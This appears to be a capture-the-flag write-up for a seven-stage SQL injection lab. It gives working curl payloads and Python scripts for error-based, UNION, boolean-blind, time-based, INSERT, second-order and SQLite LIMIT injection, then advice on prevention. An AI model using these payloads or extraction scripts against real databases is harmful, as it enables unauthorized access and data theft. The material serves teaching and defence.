# Ho! Ho! Holy s**t that's a lot of SQLi — Write-up

## Challenge overview

The Elf Break Room is a North Pole staff portal containing seven independent activities. Each activity uses a separate database identity and contains a different SQL injection pattern. The objective is to recover one flag from each activity in the order shown on the home page.

The first six stages use MariaDB. The final stage uses SQLite because SQLite accepts scalar expressions and subqueries in `LIMIT`, while MariaDB's `LIMIT` grammar does not provide the same useful injection surface.

In archived request examples, `$TARGET` represents the challenge origin used during the event.

## Initial enumeration

Opening the portal reveals these endpoints:

| Stage | Activity | Endpoint |
|---|---|---|
| 1 | Candy Cane Scoreboard | `/activity-candy.php` |
| 2 | Snowball League | `/activity-snowball.php` |
| 3 | Naughty-or-Nice Checker | `/activity-parcel.php` |
| 4 | Reindeer Race Tracker | `/activity-race.php` |
| 5 | Secret Santa Wish Wall | `/activity-wishes.php` |
| 6 | Elf Nickname Registry | `/activity-nickname.php` |
| 7 | Stocking Search | `/activity-stocking.php` |

Normal sample values such as `MINT-104`, `Snowball Sprint`, `NP-STAR-1205` and `DASH-01` confirm that each activity is backed by stored data. A single quote in the relevant inputs reveals that the activities handle SQL syntax differently.

## Flag 1 — Candy Cane Scoreboard

The `badge` parameter is placed directly inside a quoted MariaDB predicate:

```sql
SELECT name, workshop, canes_packed
FROM elves
WHERE badge_code = '$badge'
```

Unlike the other pages, the scoreboard deliberately displays the database error. MariaDB's `UPDATEXML()` function includes its second argument in an XPath parsing error, so a scalar subquery can place database content into that error.

XPath errors truncate their text, so extract the flag in two chunks:

```bash
curl -sG "$TARGET/activity-candy.php" \
  --data-urlencode "badge=' AND UPDATEXML(1,CONCAT(0x7e,(SELECT SUBSTRING(flag,1,30) FROM flag),0x7e),1)-- -"

curl -sG "$TARGET/activity-candy.php" \
  --data-urlencode "badge=' AND UPDATEXML(1,CONCAT(0x7e,(SELECT SUBSTRING(flag,31) FROM flag),0x7e),1)-- -"
```

The two errors contain:

```text
~[partial flag value omitted]~
~a63439c}~
```

Combining them gives:

```text
[flag value intentionally omitted]
```

## Flag 2 — Snowball League

The event filter is interpolated into a query that returns three columns:

```sql
SELECT id, elf_name, score
FROM scores
WHERE event = '$event'
ORDER BY score DESC
```

The table on the page renders the second returned column as the elf name. A three-column UNION can therefore put the flag in that position:

```bash
curl -sG "$TARGET/activity-snowball.php" \
  --data-urlencode "event=' UNION SELECT 1,flag,3 FROM flag-- -"
```

The injected row appears in the standings and reveals:

```text
[flag value intentionally omitted]
```

## Flag 3 — Naughty-or-Nice Checker

The parcel checker returns only one of two states: `Manifest match` or `No manifest match`. Its query is:

```sql
SELECT id FROM parcels WHERE tracking_code = '$code' LIMIT 1
```

No selected data is displayed, but an injected condition can control whether the query returns a row. For example, the following condition is true because the flag starts with lowercase `f`, whose ASCII value is 102:

```bash
curl -sG "$TARGET/activity-parcel.php" \
  --data-urlencode "code=' OR ASCII(SUBSTRING((SELECT flag FROM flag),1,1))=102-- -"
```

Changing `102` to `103` produces the negative state. Repeat this test for each character, preferably with binary search. The complete extraction logic is:

```python
import os, urllib.parse, urllib.request

target = os.environ["TARGET"] + "/activity-parcel.php"
flag = ""

for position in range(1, 39):
    low, high = 31, 127
    while high - low > 1:
        middle = (low + high) // 2
        payload = (
            "' OR ASCII(SUBSTRING((SELECT flag FROM flag),"
            f"{position},1))>{middle}-- -"
        )
        url = target + "?" + urllib.parse.urlencode({"code": payload})
        body = urllib.request.urlopen(url).read().decode()
        if "Manifest match" in body:
            low = middle
        else:
            high = middle
    flag += chr(high)

print(flag)
```

This recovers:

```text
[flag value intentionally omitted]
```

## Flag 4 — Reindeer Race Tracker

The race tracker interpolates `tag` into another quoted query:

```sql
SELECT lane_number FROM racers WHERE tag = '$tag' LIMIT 1
```

However, the response always says `Timing request received`, whether the query finds a row, returns no rows or encounters an error. The useful signal is response time. `SLEEP()` can be conditional on one character of the flag:

```bash
curl -sG -o /dev/null -w '%{time_total}\n' \
  --data-urlencode "tag=DASH-01' AND IF(ASCII(SUBSTRING((SELECT flag FROM flag),1,1))=102,SLEEP(0.2),0)-- -" \
  "$TARGET/activity-race.php"
```

Using a real tag before the injected quote ensures that only one row evaluates the delay. A correct guess takes roughly 0.2 seconds longer than an incorrect guess.

The flag format is known, so each unknown character can be tested against the hexadecimal alphabet:

```python
import os, time, urllib.parse, urllib.request

target = os.environ["TARGET"] + "/activity-race.php"
flag = "flag{"

for position in range(6, 38):
    for candidate in "0123456789abcdef":
        payload = (
            "DASH-01' AND IF(SUBSTRING((SELECT flag FROM flag),"
            f"{position},1)='{candidate}',SLEEP(0.2),0)-- -"
        )
        url = target + "?" + urllib.parse.urlencode({"tag": payload})
        started = time.monotonic()
        urllib.request.urlopen(url).read()
        if time.monotonic() - started > 0.15:
            flag += candidate
            break

print(flag + "}")
```

This recovers:

```text
[flag value intentionally omitted]
```

## Flag 5 — Secret Santa Wish Wall

The wish form creates this statement from the submitted values:

```sql
INSERT INTO wishes (sender, wish) VALUES ('$sender', '$wish')
```

The page then displays the newest wishes. Close the original value tuple, add a second tuple whose wish comes from a scalar subquery, and comment out the original closing characters:

```bash
curl -s -X POST "$TARGET/activity-wishes.php" \
  --data-urlencode 'sender=Tinsel' \
  --data-urlencode "wish=x'),('North Star',(SELECT flag FROM flag))-- -"
```

The effective query is equivalent to:

```sql
INSERT INTO wishes (sender, wish)
VALUES ('Tinsel', 'x'), ('North Star', (SELECT flag FROM flag))
```

The second note on the wall contains:

```text
[flag value intentionally omitted]
```

## Flag 6 — Elf Nickname Registry

This stage chains two vulnerable SQL statements in a single request. Crucially, the statements use different database accounts and different schemas.

The first account can read only the staff directory database, which does **not** contain a flag:

```sql
SELECT nickname
FROM directory
WHERE username = '$username'
```

The application takes the `nickname` returned by that query and inserts it directly into a new statement executed by the separate prize-ledger account:

```sql
SELECT id, nickname, prize
FROM awards
WHERE nickname = '$resolvedNickname'
```

The flag exists only in the prize-ledger database. Trying to reference `hh_second_awards.flag` from the first injection fails because the directory account has no privileges on that schema. The first injection must instead manufacture text that will become a second injection.

The required value for the second query is:

```text
' UNION SELECT 1,flag,'North Star' FROM flag-- -
```

Use doubled SQL quotes inside a string literal to make the first UNION return that exact value. Submit this as the workshop username:

```bash
curl -sG "$TARGET/activity-nickname.php" \
  --data-urlencode "username=' UNION SELECT ''' UNION SELECT 1,flag,''North Star'' FROM flag-- -'-- -"
```

The first query becomes equivalent to:

```sql
SELECT nickname FROM directory WHERE username = ''
UNION SELECT ''' UNION SELECT 1,flag,''North Star'' FROM flag-- -'
```

Its crafted result is then interpolated into the second database's statement:

```sql
SELECT id, nickname, prize FROM awards WHERE nickname = ''
UNION SELECT 1,flag,'North Star' FROM flag-- -'
```

The returned award row reveals:

```text
[flag value intentionally omitted]
```

The page displays errors from both database stages. This helps distinguish malformed syntax in the directory query from malformed syntax in the generated prize-ledger query.

## Flag 7 — Stocking Search

The search text is correctly bound as a SQLite parameter, but the result limit is concatenated:

```sql
SELECT sku, name, category, shelf
FROM items
WHERE name LIKE :search OR category LIKE :search OR sku LIKE :search
ORDER BY name
LIMIT $limit
```

SQLite accepts a scalar expression in `LIMIT`. A subquery can return seven results when a guessed condition is true and one result when false:

```bash
curl -sG "$TARGET/activity-stocking.php" \
  --data-urlencode 'search=' \
  --data-urlencode "limit=(SELECT CASE WHEN substr(flag,1,5)='flag{' THEN 7 ELSE 1 END FROM flag)"
```

The catalogue summary says `7 items shown`. Replacing `flag{` with an incorrect guess changes it to `1 item shown`. Test each hexadecimal character in turn:

```python
import os, urllib.parse, urllib.request

target = os.environ["TARGET"] + "/activity-stocking.php"
flag = "flag{"

for position in range(6, 38):
    for candidate in "0123456789abcdef":
        limit = (
            "(SELECT CASE WHEN substr(flag,"
            f"{position},1)='{candidate}' THEN 7 ELSE 1 END FROM flag)"
        )
        query = urllib.parse.urlencode({"search": "", "limit": limit})
        body = urllib.request.urlopen(target + "?" + query).read().decode()
        if "<strong>7</strong> items shown" in body:
            flag += candidate
            break

print(flag + "}")
```

This recovers:

```text
[flag value intentionally omitted]
```

The SQLite connection is opened read-only and uses an authorizer that denies writes, attachment, pragmas and unapproved functions. This keeps the intended expression-based read primitive while preventing database modification, extension loading and file-oriented shortcuts.

## Why the vulnerabilities exist

All seven flaws come from allowing data to become SQL structure. Error, UNION, Boolean and timing techniques are different observation methods against fundamentally unsafe string interpolation. INSERT injection shows that non-SELECT statements are equally vulnerable. The chained second-order stage shows how the output of one database operation can become an injection payload for another trust boundary. LIMIT injection shows that numeric and structural query clauses also require safe handling.

## Production prevention

In a production application:

- Use prepared statements for every value, including INSERT data and later use of previously stored data.
- For structural clauses that cannot be parameterised, such as some sort or limit expressions, accept only a strict server-side allowlist or parse and cast to a bounded integer.
- Return generic errors to users and keep detailed database errors in protected server logs.
- Apply least-privilege database accounts as defence in depth, but do not treat privilege separation as a substitute for parameterisation.
- Add automated tests that submit quotes and SQL metacharacters to every input and confirm that they remain data.
- Avoid timing differences and other observable response variations when processing sensitive lookups.

The challenge intentionally violates the parameterisation rules inside an isolated, disposable training container while retaining per-stage privilege separation to prevent one injection from bypassing the remaining stages.
